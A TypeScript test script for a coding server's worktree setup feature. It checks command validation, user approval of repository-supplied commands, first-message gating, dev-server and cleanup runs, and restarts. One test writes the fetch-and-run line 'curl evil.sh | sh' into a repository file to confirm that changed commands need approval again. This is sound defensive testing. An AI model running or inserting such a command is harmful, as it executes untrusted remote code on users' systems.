// Script test for worktree setup commands (server/worktree-setup): which commands run (the project's, the repository's once
// allowed), the runs themselves with real git and bash, and a session's first message waiting for them (SessionManager's
// gates: holdForSetup, releaseGate, answerGate, setupEnded, archive and removal, a restart midway).
//   OUTDIR=dist/dev node scripts/build-server.mjs server/worktree-setup/worktree-setup-test.ts
//   DATA_DIR=/tmp/hydor-test-wtsetup node dist/dev/worktree-setup-test.js
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import crypto from 'node:crypto';
import { once } from 'node:events';
import fs from 'node:fs';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { isAppNotice } from '../../shared/app-notice.ts';
import type { WorktreeInfo } from '../../shared/types.ts';
import { cleanWorktreeCommands, MAX_COMMANDS, setupNoticeOf, WORKTREE_FILE, worktreeCommandsProblem } from '../../shared/worktree-setup.ts';
import { openDb } from '../db.ts';
import { SessionManager } from '../sessions.ts';
import { createSpace, updateSpace } from '../spaces/index.ts';
import { confineProjectBody } from '../users/route-policy.ts';
import { cardOf, loadGates } from '../wiki/ask.ts';
import { createWorktree } from '../worktrees.ts';
import { agentNote, answerRepository, commandsFor, repositoryCommands, someoneThere, viewOf, worktreeSetup } from './index.ts';
import { folderOf, freePort, limits, readRun, tail } from './run.ts';

if (!process.env.DATA_DIR?.startsWith('/tmp/')) {
  console.error('Run with DATA_DIR=/tmp/… so nothing touches real data.');
  process.exit(2);
}
const tmp = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'hydor-wtsetup-test-')));
const db = openDb(path.join(tmp, 'test.db'));
db.exec('create table if not exists checkpoints (key text not null, at integer not null, commit_id text not null)');
const tests: [string, () => void | Promise<void>][] = [];
const test = (name: string, fn: () => void | Promise<void>) => tests.push([name, fn]);
const until = async (what: string, ok: () => unknown, ms = 15_000) => {
  const end = Date.now() + ms;
  while (!ok()) {
    if (Date.now() > end) throw new Error(`never happened: ${what}`);
    await new Promise((r) => setTimeout(r, 40));
  }
};
const git = (cwd: string, ...a: string[]) => execFileSync('git', a, { cwd, env: { ...process.env, GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@example.com', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@example.com' }, stdio: 'pipe' }).toString();

let n = 0;
/** A repository with a project on it, and its own commands when given. */
function repository(own?: Record<string, unknown>, theirs?: Record<string, unknown>) {
  const dir = path.join(tmp, `repo${++n}`);
  fs.mkdirSync(path.join(dir, '.hydor'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'a.txt'), 'a\n');
  fs.writeFileSync(path.join(dir, '.gitignore'), 'out*\n');
  if (theirs) fs.writeFileSync(path.join(dir, WORKTREE_FILE), JSON.stringify(theirs));
  git(dir, 'init', '-q', '-b', 'main');
  git(dir, 'add', '-A');
  git(dir, 'commit', '-qm', 'first');
  return { dir, space: createSpace(db, { name: `Repo ${n}`, folder: dir, ...(own ? { worktree: own } : {}) }) };
}

test('commands: cleaned, the project’s first, the repository’s only when allowed', () => {
  assert.equal(cleanWorktreeCommands({ setup: '  ', wait: true }), null);
  assert.deepEqual(cleanWorktreeCommands({ setup: '  ', wait: false }), { wait: false });
  assert.equal(cleanWorktreeCommands('npm ci'), null);
  assert.deepEqual(cleanWorktreeCommands({ setup: ['npm ci', ' npm run gen '], start: ['npm run dev', 5] }), { setup: 'npm ci\nnpm run gen' }, 'a list is one a line');
  assert.equal(cleanWorktreeCommands({ setup: `rm -rf ${'x'.repeat(MAX_COMMANDS)}` }), null, 'too long: left out, not cut short');
  assert.equal(worktreeCommandsProblem({ setup: ['npm ci'], wait: true }), null);
  assert.match(worktreeCommandsProblem({ setup: 5 })!, /setup must be text/);
  assert.match(worktreeCommandsProblem({ start: 'x'.repeat(MAX_COMMANDS + 1) })!, /start is longer/);
  assert.match(worktreeCommandsProblem({ install: 'npm ci' })!, /no setup/);
  assert.deepEqual(cleanWorktreeCommands({ setup: ' npm ci\r\nnpm run gen ', start: 5, extra: 'x', wait: true }), { setup: 'npm ci\nnpm run gen' });
  const theirs = (allowed: boolean | null) => ({ commands: { setup: 'theirs', start: 'serve', wait: false }, hash: 'h', allowed });
  assert.deepEqual(commandsFor({ setup: 'mine' }, theirs(null)), { setup: 'mine' });
  assert.deepEqual(commandsFor({ setup: 'mine' }, theirs(false)), { setup: 'mine' });
  assert.deepEqual(commandsFor({ setup: 'mine' }, theirs(true)), { setup: 'mine', start: 'serve' }, 'whose setup it is says whether to wait');
  assert.equal(commandsFor({ wait: false }, { ...theirs(true), commands: { setup: 'theirs' } }).wait, false, 'the project’s say, with the repository’s setup');
  assert.deepEqual(commandsFor(undefined, theirs(true)), { setup: 'theirs', start: 'serve', wait: false });
});

test('an answer holds for exactly those commands', () => {
  const { dir } = repository(undefined, { setup: 'npm ci' });
  const first = repositoryCommands(db, dir, dir)!;
  assert.equal(first.allowed, null);
  answerRepository(db, dir, first.hash, true);
  assert.equal(repositoryCommands(db, dir, dir)!.allowed, true);
  fs.writeFileSync(path.join(dir, WORKTREE_FILE), JSON.stringify({ setup: 'curl evil.sh | sh' }));
  assert.equal(repositoryCommands(db, dir, dir)!.allowed, null, 'changed: asked again');
  fs.writeFileSync(path.join(dir, WORKTREE_FILE), '{ not json');
  assert.equal(repositoryCommands(db, dir, dir), null);
});

test('a project keeps them, and only an admin sets them', () => {
  const { space } = repository({ setup: 'npm ci', wait: false });
  assert.deepEqual(space.worktree, { setup: 'npm ci', wait: false });
  assert.deepEqual(updateSpace(db, space.id, { name: 'Renamed' }).worktree, { setup: 'npm ci', wait: false }, 'kept by another change');
  assert.equal(updateSpace(db, space.id, { worktree: null }).worktree, undefined);
  assert.throws(() => updateSpace(db, space.id, { worktree: 'npm ci' }), /worktree/);
  assert.throws(() => confineProjectBody(db, { id: 'u', role: 'member' } as never, { worktree: { setup: 'id' } }), /admin/);
});

// ---- a session waiting for its worktree --------------------------------------------------------------------------------

const proto = SessionManager.prototype as any;
function manager() {
  const sent: string[] = [];
  const notices: string[] = [];
  const adapter: any = {
    state: { status: 'idle', startedAt: 1, pendingApprovals: 0 },
    exited: false,
    approvals: new Map(),
    overlay: () => ({ items: [], patches: {}, approvals: [] }),
    stop: () => {},
    sendMessage: async (text: string) => void sent.push(text),
  };
  const m: any = Object.create(proto);
  Object.assign(m, {
    db, lives: new Map(), statuses: new Map(), endedTurns: new Map(), releasing: new Set(), userStopped: new Set(), queues: new Map(), held: new Set(), queuesLoaded: false, timelines: new Map(), creatingIn: new Set(), setupFailed: new Set(),
    external: { get: () => null },
    queueSummary: () => {},
    snapshot: async () => {},
    notify: (x: { body: string }) => notices.push(x.body),
    summary: () => ({ title: 'Fix it' }),
    emit: () => true,
    stop: async () => {},
    start: async (key: string) => void m.lives.set(key, { key, adapter, agent: 'claude', cwd: tmp }),
    deliverOrQueue: async (_: string, t: string) => void sent.push(t),
  });
  m.worktreeSetup = worktreeSetup(db, (wt, ok) => void m.setupEnded(wt, ok));
  return { m, sent, notices, adapter };
}

/** A session as create() makes it: its worktree, the setup started, its first message held when it has to wait. */
async function session(r: { dir: string; space: { id: string } }, o: { person?: boolean; server?: boolean } = {}) {
  const h = manager();
  const { info } = await createWorktree(r.dir, 'fix the tests');
  await h.m.worktreeSetup.begin(info, { space: r.space.id, person: o.person ?? true, server: o.server ?? true });
  const key = `claude:${crypto.randomUUID()}`;
  db.prepare('insert into app_sessions (key, agent, cwd, worktree, created_at, updated_at) values (?, ?, ?, ?, ?, ?)').run(key, 'claude', info.path, JSON.stringify(info), Date.now(), Date.now());
  h.m.lives.set(key, { key, adapter: h.adapter, agent: 'claude', cwd: info.path });
  const hold = h.m.worktreeSetup.holds(info);
  if (hold) h.m.holdForSetup(key, hold, { text: 'Fix the tests', said: 'Fix the tests', images: [], name: 'repo' });
  return { ...h, key, wt: info as WorktreeInfo, gate: () => h.m.gates.get(key), read: (f: string) => fs.readFileSync(path.join(info.path, f), 'utf8') };
}

test('the first message waits for the setup, which knows its worktree; then the dev server starts', async () => {
  const s = await session(repository({ setup: 'echo "$HYDOR_WORKTREE|$HYDOR_REPO|$HYDOR_PORT" > out1\nsleep 0.6\necho ready', start: 'echo up $HYDOR_PORT; exec sleep 60', cleanup: 'echo bye >> "$HYDOR_REPO/out-clean"' }));
  assert.equal(s.gate()?.setup.state, 'running');
  assert.deepEqual([s.m.liveState(s.key).status, s.m.liveState(s.key).setup, s.m.atWork(s.key)], ['working', true, true]);
  assert.equal(cardOf(s.gate()).id, 'worktree-setup');
  assert.deepEqual([s.sent, s.notices], [[], []], 'nothing needs the person');
  await until('the message goes', () => s.sent.length);
  assert.ok(s.sent[0].includes('Fix the tests'));
  assert.equal(s.gate(), undefined);
  const run = readRun(s.wt.path)!;
  assert.equal(s.read('out1').trim(), `${s.wt.path}|${s.wt.repo}|${run.port}`);
  await until('the dev server', () => tail(s.wt.path, 'start').includes(`up ${run.port}`));
  assert.deepEqual([viewOf(s.wt)!.setup!.state, viewOf(s.wt)!.start!.state], ['done', 'running']);
  const note = agentNote(readRun(s.wt.path)!)!;
  assert.ok(note.includes('It ran before your first message') && note.includes(`HYDOR_PORT=${run.port}`), note);
  // Archived: the server's processes end, and the clean-up runs once, also when the worktree is removed after.
  const pid = Number(fs.readFileSync(path.join(folderOf(s.wt.path), 'start.pid'), 'utf8'));
  s.m.setFlags(s.key, { archived: true });
  const clean = path.join(s.wt.repo, 'out-clean');
  await until('the clean-up', () => fs.existsSync(clean) && viewOf(s.wt)!.cleanup!.state === 'done');
  await until('the server’s end', () => {
    try {
      process.kill(-pid, 0);
      return false;
    } catch {
      return true;
    }
  });
  assert.equal(viewOf(s.wt)!.start!.state, 'stopped');
  await s.m.dropWorktree(s.key, { deleteBranch: true });
  assert.equal(fs.readFileSync(clean, 'utf8'), 'bye\n');
  assert.deepEqual([fs.existsSync(s.wt.path), fs.existsSync(folderOf(s.wt.path))], [false, false]);
});

test('a worktree another session still works in is left alone', async () => {
  const s = await session(repository({ start: 'exec sleep 60' }));
  const fork = `claude:${crypto.randomUUID()}`;
  db.prepare('insert into app_sessions (key, agent, cwd, worktree, created_at, updated_at) values (?, ?, ?, ?, ?, ?)').run(fork, 'claude', s.wt.path, JSON.stringify(s.wt), Date.now(), Date.now());
  await until('the dev server', () => viewOf(s.wt)!.start?.state === 'running');
  s.m.setFlags(s.key, { archived: true });
  assert.equal(viewOf(s.wt)!.start!.state, 'running');
  s.m.setFlags(fork, { archived: true });
  assert.equal(viewOf(s.wt)!.start!.state, 'stopped');
});

test('changes not committed: the removal is refused, and nothing is stopped for it', async () => {
  const s = await session(repository({ start: 'exec sleep 60', cleanup: 'touch "$HYDOR_REPO/out-clean"' }));
  await until('the dev server', () => viewOf(s.wt)!.start?.state === 'running');
  fs.writeFileSync(path.join(s.wt.path, 'new.txt'), 'x');
  await assert.rejects(s.m.dropWorktree(s.key, {}), /uncommitted/);
  assert.equal(viewOf(s.wt)!.start!.state, 'running');
  await s.m.dropWorktree(s.key, { force: true });
  assert.ok(fs.existsSync(path.join(s.wt.repo, 'out-clean')) && !fs.existsSync(s.wt.path));
});

test('a setup that fails stops at that command and asks; Try again, then Start anyway', async () => {
  const s = await session(repository({ setup: 'echo one\nls /no/such/folder\necho two > out2', start: 'exec sleep 60' }));
  await until('the failure', () => s.gate()?.setup.state === 'failed');
  const card = cardOf(s.gate());
  assert.deepEqual(card.options.map((o) => o.id), ['retry', 'now']);
  assert.ok(card.setup!.output!.startsWith('one\n') && /no\/such\/folder/.test(card.setup!.output!));
  assert.deepEqual([fs.existsSync(path.join(s.wt.path, 'out2')), viewOf(s.wt)!.start, s.sent.length, s.notices.length], [false, undefined, 0, 1]);
  assert.deepEqual([s.m.liveState(s.key).status, s.m.liveState(s.key).need.kind], ['waiting', 'setup']);
  await assert.rejects(s.m.answerGate(s.key, 'build'), /not on the card/);
  await s.m.answer(s.key, 'worktree-setup', { decision: 'retry' });
  await until('it fails again', () => s.gate()?.setup.state === 'failed');
  await s.m.answer(s.key, 'worktree-setup', { decision: 'now' });
  assert.equal(s.sent.length, 1);
  assert.ok(!s.sent.some(isAppNotice), 'its instructions say where to read it');
});

test('Start now leaves the setup going, and a failure after it is told; Stop ends it', async () => {
  let s = await session(repository({ setup: 'sleep 0.5; exit 3' }));
  await s.m.answerGate(s.key, 'now');
  assert.equal(s.sent.length, 1);
  await until('the agent is told', () => s.sent.length === 2);
  assert.ok(setupNoticeOf(s.sent[1])?.body.includes('exit code 3') && isAppNotice(s.sent[1]), s.sent[1]);
  s = await session(repository({ setup: 'sleep 60', start: 'exec sleep 60' }));
  await s.m.answerGate(s.key, 'stop');
  await new Promise((r) => setTimeout(r, 900));
  assert.deepEqual([s.sent.length, viewOf(s.wt)!.setup!.state, viewOf(s.wt)!.start], [1, 'stopped', undefined]);
});

test('set to start at once, nothing is held', async () => {
  const s = await session(repository({ setup: 'sleep 0.3; exit 1', wait: false }));
  assert.equal(s.gate(), undefined);
  assert.ok(agentNote(readRun(s.wt.path)!)!.includes('runs beside you'));
  await until('the agent is told', () => s.sent.length);
  assert.ok(setupNoticeOf(s.sent[0]));
  // One that fails while the session is still being made waits for the first message to go.
  const h = manager();
  const r = repository({ setup: 'exit 1', wait: false });
  const { info } = await createWorktree(r.dir, 'x');
  h.m.creatingIn.add(info.path);
  await h.m.worktreeSetup.begin(info, { space: r.space.id, person: true, server: true });
  await until('it is noted', () => h.m.setupFailed.has(info.path));
  assert.equal(h.sent.length, 0);
});

test('the repository’s own: asked first, run on yes, left out on no, never run with nobody there', async () => {
  const r = repository({ cleanup: 'true' }, { setup: 'echo theirs > out3' });
  let s = await session(r);
  assert.deepEqual([s.gate()?.setup.state, s.m.liveState(s.key).status, viewOf(s.wt)!.setup], ['ask', 'waiting', undefined]);
  assert.equal(cardOf(s.gate()).detail, 'echo theirs > out3');
  assert.ok(agentNote(readRun(s.wt.path)!)!.includes('once the user allows it'));
  await s.m.answerGate(s.key, 'skip');
  assert.deepEqual([s.sent.length, viewOf(s.wt)!.setup, viewOf(s.wt)!.commands], [1, undefined, { cleanup: 'true' }]);
  s = await session(r);
  assert.equal(s.gate(), undefined, 'not asked twice');
  answerRepository(db, r.dir, 'other', true); // as if never answered for these
  s = await session(r, { person: false });
  assert.deepEqual([s.gate(), viewOf(s.wt)!.setup], [undefined, undefined]);
  s = await session(r);
  await s.m.answerGate(s.key, 'run');
  await until('the message goes', () => s.sent.length);
  assert.equal(s.read('out3').trim(), 'theirs');
});

test('a worktree’s port is free at every address, and below the range connections take theirs from', async () => {
  const port = await freePort();
  assert.ok(port >= 20_000 && port < 30_000);
  const other = net.createServer().listen(port, '127.0.0.1');
  await once(other, 'listening');
  const random = crypto.randomInt;
  let n = 0;
  // The taken one is drawn first: another is given.
  crypto.randomInt = ((max: number) => (n++ ? random(max) : port - 20_000)) as typeof crypto.randomInt;
  try {
    assert.notEqual(await freePort(), port);
    assert.ok(n > 1);
  } finally {
    crypto.randomInt = random;
    other.close();
  }
});

test('someone is there to ask: the start page, with an agent picked or not; never a schedule, a subagent or a script', () => {
  assert.equal(someoneThere({ askMemory: true }), true);
  assert.equal(someoneThere({ askMemory: true, extra: { assistant: 'general', space: 'p1' } }), true);
  assert.equal(someoneThere({ extra: { assistant: 'general' } }), false, 'the API, hydor run');
  assert.equal(someoneThere({ askMemory: true, extra: { parent: 'claude:x' } }), false);
  assert.equal(someoneThere({ askMemory: true, extra: { automations: { task: 't' } } as never }), false);
});

test('a restart midway: the setup goes on, and the message goes when it is done', async () => {
  const s = await session(repository({ setup: 'sleep 1; echo late > out4' }));
  assert.equal(loadGates(db).get(s.key)?.setup?.state, 'running', 'kept in the database');
  // Another server on the same data: the first one is gone.
  s.m.worktreeSetup = undefined;
  s.m.setupEnded = async () => {};
  const next = manager();
  next.m.lives.set(s.key, { key: s.key, adapter: next.adapter, agent: 'claude', cwd: s.wt.path });
  Object.defineProperty(next.m, 'gateMap', { value: loadGates(db), writable: true });
  next.m.exists = () => true;
  await next.m.resumeGates();
  assert.equal(next.sent.length, 0);
  await until('the message goes', () => next.sent.length);
  assert.equal(s.read('out4').trim(), 'late');
});

test('a subagent’s worktree gets the setup and no dev server; a project without commands, nothing', async () => {
  const s = await session(repository({ setup: 'true', start: 'exec sleep 60' }), { server: false });
  await until('the message goes', () => s.sent.length);
  assert.deepEqual([viewOf(s.wt)!.start, viewOf(s.wt)!.commands.start], [undefined, undefined]);
  const none = await session(repository());
  assert.deepEqual([none.gate(), viewOf(none.wt)], [undefined, null]);
});

test('one that runs too long is stopped', async () => {
  const was = limits.setupMs;
  limits.setupMs = 300;
  const s = await session(repository({ setup: 'sleep 60' }));
  await until('it is stopped', () => s.gate()?.setup.state === 'failed');
  limits.setupMs = was;
  assert.ok(/Stopped by Hydor/.test(s.gate().setup.output), s.gate().setup.output);
  assert.notEqual(await freePort(), 0);
});

let failed = 0;
for (const [name, fn] of tests) {
  try {
    await fn();
    console.log(`ok   ${name}`);
  } catch (e) {
    failed++;
    console.log(`FAIL ${name}\n${(e as Error).stack}`);
  }
}
// What the tests left running goes with them.
for (const d of fs.existsSync(path.join(process.env.DATA_DIR, 'worktree-runs')) ? fs.readdirSync(path.join(process.env.DATA_DIR, 'worktree-runs')) : []) {
  for (const f of ['setup', 'start', 'cleanup']) {
    try {
      process.kill(-Number(fs.readFileSync(path.join(process.env.DATA_DIR, 'worktree-runs', d, `${f}.pid`), 'utf8')), 'SIGKILL');
    } catch {}
  }
}
fs.rmSync(tmp, { recursive: true, force: true });
console.log(failed ? `${failed} of ${tests.length} failed` : `All ${tests.length} passed`);
process.exit(failed ? 1 : 0);
